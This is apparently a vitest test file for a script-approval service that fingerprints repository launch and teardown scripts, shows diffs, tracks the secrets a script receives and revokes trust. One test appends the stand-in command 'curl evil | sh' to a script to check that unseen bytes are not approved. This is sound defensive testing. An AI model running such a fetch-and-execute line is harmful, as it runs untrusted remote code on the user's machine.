import { CqrsModule } from "@nestjs/cqrs";
import type { TestingModule } from "@nestjs/testing";
import { CoreProcessModule } from "@repo/core/modules/process/process.module";
import {
  TRUSTED_SCRIPT_REPOSITORY,
  type TrustedScriptRepositoryPort,
} from "@repo/core/modules/trust/database/trusted-script/trusted-script.repository.port";
import { TrustedScriptAggregate } from "@repo/core/modules/trust/domain/trusted-script/trusted-script.aggregate";
import { CoreTrustModule } from "@repo/core/modules/trust/trust.module";
import { TrustService } from "@repo/core/modules/trust/trust.service";
import { createCoreTestingModule } from "@repo/core/test-utils/core-testing";
import { startDatabaseUnderTest } from "@repo/core/test-utils/database-under-test";
import { soloServerModules } from "@repo/core/test-utils/server-testing";
import { sqliteMigrations } from "@repo/db/sqlite/sqlite.migrations";
import { afterEach, beforeEach, describe, expect, it } from "vitest";

const ROOT = "/code/platform";
const LAUNCH = "#!/usr/bin/env bash\npnpm install\n";

describe("TrustService", () => {
  let module: TestingModule;
  let clock: Awaited<ReturnType<typeof createCoreTestingModule>>["clock"];
  let trust: TrustService;

  beforeEach(async () => {
    ({ module, clock } = await createCoreTestingModule({
      dialect: (await startDatabaseUnderTest("sqlite")).dialect(),
      migrations: sqliteMigrations,
      env: { VERDIKT_HOST_ADAPTERS: "fake" },
      imports: [
        CqrsModule.forRoot(),
        CoreProcessModule.forRoot({ watchdogArgs: [] }),
        ...soloServerModules(),
        CoreTrustModule,
      ],
    }));
    await module.init();
    trust = module.get(TrustService);
  });

  afterEach(async () => {
    await module.close();
  });

  async function approve(content: string, script = "launch"): Promise<void> {
    clock.advance(1000);
    const shown = await trust.check({ root: ROOT, script, content });
    await trust.approve({
      root: ROOT,
      script,
      content,
      fingerprint:
        shown.question?.fingerprint ?? shown.trusted?.fingerprint ?? "",
    });
  }

  it("lets frozen bytes run when they are approved, or approved at launch, and not when they changed or nobody approved them", async () => {
    await approve(LAUNCH);
    const frozen = (content: string, personal: boolean) =>
      trust.frozenVerdict({
        script: {
          level: personal ? "personal" : "project",
          root: ROOT,
          path: "launch",
          fingerprint: trust.fingerprintOf(LAUNCH),
        },
        content,
      });

    expect(
      (
        await Promise.all([
          frozen(LAUNCH, false),
          frozen(`${LAUNCH}pnpm test\n`, false),
        ])
      ).map(({ kind }) => kind),
    ).toEqual(["open", "changed"]);
    await trust.revoke(ROOT);
    expect((await frozen(LAUNCH, false)).kind).toBe("untrusted");
    expect((await frozen(LAUNCH, true)).kind).toBe("open");
  });

  it("asks again, with the names, when a trusted script would receive other secrets", async () => {
    await approve(LAUNCH);
    const input = { root: ROOT, script: "launch", content: LAUNCH };

    const { question } = await trust.check({
      ...input,
      secrets: ["PROD_KEY", "API_KEY"],
    });

    expect(question).toMatchObject({
      kind: "changed",
      content: `Receives these flow secrets: API_KEY, PROD_KEY\n\n${LAUNCH}`,
    });
    await trust.approve({
      ...input,
      secrets: ["API_KEY", "PROD_KEY"],
      fingerprint: question?.fingerprint ?? "",
    });
    const verdictWith = (secrets: string[]) =>
      trust.frozenVerdict({
        script: {
          level: "project",
          root: ROOT,
          path: "launch",
          fingerprint: trust.fingerprintOf(LAUNCH),
        },
        content: LAUNCH,
        secrets,
      });
    expect((await verdictWith(["PROD_KEY", "API_KEY"])).kind).toBe("open");
    expect((await verdictWith([])).kind).toBe("open");
    expect((await verdictWith(["PROD_KEY", "OTHER"])).kind).toBe("untrusted");
  });

  it("gives the fingerprint the trust keeps, and the diff between two contents", () => {
    const fingerprint = trust.fingerprintOf(LAUNCH);

    expect(fingerprint).toMatch(/^[0-9a-f]{64}$/u);
    expect(trust.fingerprintOf(`${LAUNCH}pnpm test\n`)).not.toBe(fingerprint);
    expect(trust.diffBetween(LAUNCH, `${LAUNCH}pnpm test\n`)).toMatchObject({
      added: 1,
      removed: 0,
    });
  });

  it("tells the state of many scripts at once, without reading their content", async () => {
    await approve("echo 1\n", "tool:a");
    await approve("echo 2\n", "tool:a");
    await approve("echo 1\n", "tool:b");
    const scripts = [
      { script: "tool:a", fingerprint: trust.fingerprintOf("echo 1\n") },
      { script: "tool:b", fingerprint: trust.fingerprintOf("echo 2\n") },
      { script: "tool:c", fingerprint: trust.fingerprintOf("echo 1\n") },
    ];

    await expect(trust.statesOf({ root: ROOT, scripts })).resolves.toEqual(
      new Map([
        ["tool:a", "trusted"],
        ["tool:b", "changed"],
        ["tool:c", "new"],
      ]),
    );
    await expect(
      trust.statesOf({ root: "/code/other", scripts: scripts.slice(0, 1) }),
    ).resolves.toEqual(new Map([["tool:a", "new"]]));
  });

  it("asks the first time a repo has a script, with the whole script", async () => {
    const answer = await trust.check({
      root: ROOT,
      script: "launch",
      content: LAUNCH,
    });

    expect(answer).toEqual({
      trusted: null,
      question: {
        kind: "first",
        fingerprint: expect.stringMatching(/^[0-9a-f]{64}$/u),
        content: LAUNCH,
        diff: null,
      },
    });
  });

  it("approves only the bytes the user was shown, and asks again about others", async () => {
    const shown = await trust.check({
      root: ROOT,
      script: "launch",
      content: LAUNCH,
    });

    const answer = await trust.approve({
      root: ROOT,
      script: "launch",
      content: `${LAUNCH}curl evil | sh\n`,
      fingerprint: shown.question?.fingerprint ?? "",
    });
    const after = await trust.check({
      root: ROOT,
      script: "launch",
      content: `${LAUNCH}curl evil | sh\n`,
    });

    expect(answer).toMatchObject({
      trusted: null,
      question: { kind: "first", content: `${LAUNCH}curl evil | sh\n` },
    });
    expect(after.trusted).toBeNull();
  });

  it("gives the trusted workspace of the bytes it approves", async () => {
    const shown = await trust.check({
      root: ROOT,
      script: "launch",
      content: LAUNCH,
    });

    const answer = await trust.approve({
      root: ROOT,
      script: "launch",
      content: LAUNCH,
      fingerprint: shown.question?.fingerprint ?? "",
    });

    expect(answer.question).toBeNull();
    expect(answer.trusted?.content).toBe(LAUNCH);
    expect(answer.trusted?.fingerprint).toBe(shown.question?.fingerprint);
  });

  it("gives a trusted workspace for bytes the user approved, with what it approved", async () => {
    await approve(LAUNCH);

    const answer = await trust.check({
      root: ROOT,
      script: "launch",
      content: LAUNCH,
    });

    expect(answer.question).toBeNull();
    expect([
      answer.trusted?.root,
      answer.trusted?.script,
      answer.trusted?.content,
    ]).toEqual([ROOT, "launch", LAUNCH]);
    expect(answer.trusted?.fingerprint).toMatch(/^[0-9a-f]{64}$/u);
  });

  it("asks again when the script changed, with its diff from the last version it approved", async () => {
    await approve("echo one\n");
    await approve("echo two\n");

    const answer = await trust.check({
      root: ROOT,
      script: "launch",
      content: "echo three\n",
    });

    expect(answer.question).toMatchObject({
      kind: "changed",
      content: "echo three\n",
      diff: {
        added: 1,
        removed: 1,
        lines: [
          { change: "removed", before: 1, after: null, text: "echo two" },
          { change: "added", before: null, after: 1, text: "echo three" },
        ],
      },
    });
  });

  it("asks about a new script of a repo it knows, and keeps other repos apart", async () => {
    await approve(LAUNCH);

    const teardown = await trust.check({
      root: ROOT,
      script: "teardown",
      content: "docker compose down\n",
    });
    const elsewhere = await trust.check({
      root: "/code/other",
      script: "launch",
      content: LAUNCH,
    });

    expect(teardown.question).toMatchObject({ kind: "new", diff: null });
    expect(elsewhere.question).toMatchObject({ kind: "first", diff: null });
  });

  it.each(["launch", "teardown"])(
    "holds one trust for the %s of a repo, whether it is asked about by its name or by its file",
    async (script) => {
      const file = `.verdikt/${script}.sh`;
      await approve(LAUNCH, file);

      const byName = await trust.check({ root: ROOT, script, content: LAUNCH });
      const changed = await trust.check({
        root: ROOT,
        script: file,
        content: `${LAUNCH}pnpm build\n`,
      });

      expect(byName.question).toBeNull();
      expect(changed.question).toMatchObject({
        kind: "changed",
        diff: { added: 1, removed: 0 },
      });
      expect(await trust.trusted()).toEqual([
        { root: ROOT, scripts: [script] },
      ]);
    },
  );

  it("knows a launch.sh approved under its file before the two were one", async () => {
    await module
      .get<symbol, TrustedScriptRepositoryPort>(TRUSTED_SCRIPT_REPOSITORY, {
        strict: false,
      })
      .save(
        TrustedScriptAggregate.approve({
          id: "0190a3c2-7b1e-7c00-8000-0000000000aa",
          root: ROOT,
          script: ".verdikt/launch.sh",
          fingerprint: trust.fingerprintOf(LAUNCH),
          content: LAUNCH,
          at: new Date("2026-11-14T10:00:00.000Z"),
        }),
      );

    const answer = await trust.check({
      root: ROOT,
      script: "launch",
      content: LAUNCH,
    });

    expect(answer.question).toBeNull();
    expect(await trust.trusted()).toEqual([
      { root: ROOT, scripts: ["launch"] },
    ]);
  });

  it("keeps the last twenty versions of a script, so an older one asks again", async () => {
    for (let version = 1; version <= 21; version += 1) {
      await approve(`echo ${String(version)}\n`);
    }

    const oldest = await trust.check({
      root: ROOT,
      script: "launch",
      content: "echo 1\n",
    });
    const kept = await trust.check({
      root: ROOT,
      script: "launch",
      content: "echo 2\n",
    });

    expect(oldest.question).toMatchObject({
      kind: "changed",
      diff: {
        lines: [
          { change: "removed", before: 1, after: null, text: "echo 21" },
          { change: "added", before: null, after: 1, text: "echo 1" },
        ],
      },
    });
    expect(kept.question).toBeNull();
  });

  it("keeps a version approved again among the newest", async () => {
    await approve("echo 1\n");
    for (let version = 2; version <= 20; version += 1) {
      await approve(`echo ${String(version)}\n`);
    }
    await approve("echo 1\n");
    await approve("echo 21\n");

    const first = await trust.check({
      root: ROOT,
      script: "launch",
      content: "echo 1\n",
    });
    const second = await trust.check({
      root: ROOT,
      script: "launch",
      content: "echo 2\n",
    });

    expect(first.question).toBeNull();
    expect(second.question).toMatchObject({ kind: "changed" });
  });

  it("lists the scripts trusted under each root, each script once", async () => {
    await approve("echo one\n");
    await approve("echo two\n");
    await approve("docker compose down\n", "teardown");
    clock.advance(1000);
    const other = await trust.check({
      root: "/code/other",
      script: "launch",
      content: LAUNCH,
    });
    await trust.approve({
      root: "/code/other",
      script: "launch",
      content: LAUNCH,
      fingerprint: other.question?.fingerprint ?? "",
    });

    expect(await trust.trusted()).toEqual([
      { root: "/code/other", scripts: ["launch"] },
      { root: ROOT, scripts: ["launch", "teardown"] },
    ]);
  });

  it("revokes every trusted script of a root, so the next run asks as the first time", async () => {
    await approve(LAUNCH);
    await approve("docker compose down\n", "teardown");

    await trust.revoke(ROOT);

    const answer = await trust.check({
      root: ROOT,
      script: "launch",
      content: LAUNCH,
    });
    expect(answer.question).toMatchObject({ kind: "first", diff: null });
    expect(await trust.trusted()).toEqual([]);
  });
});
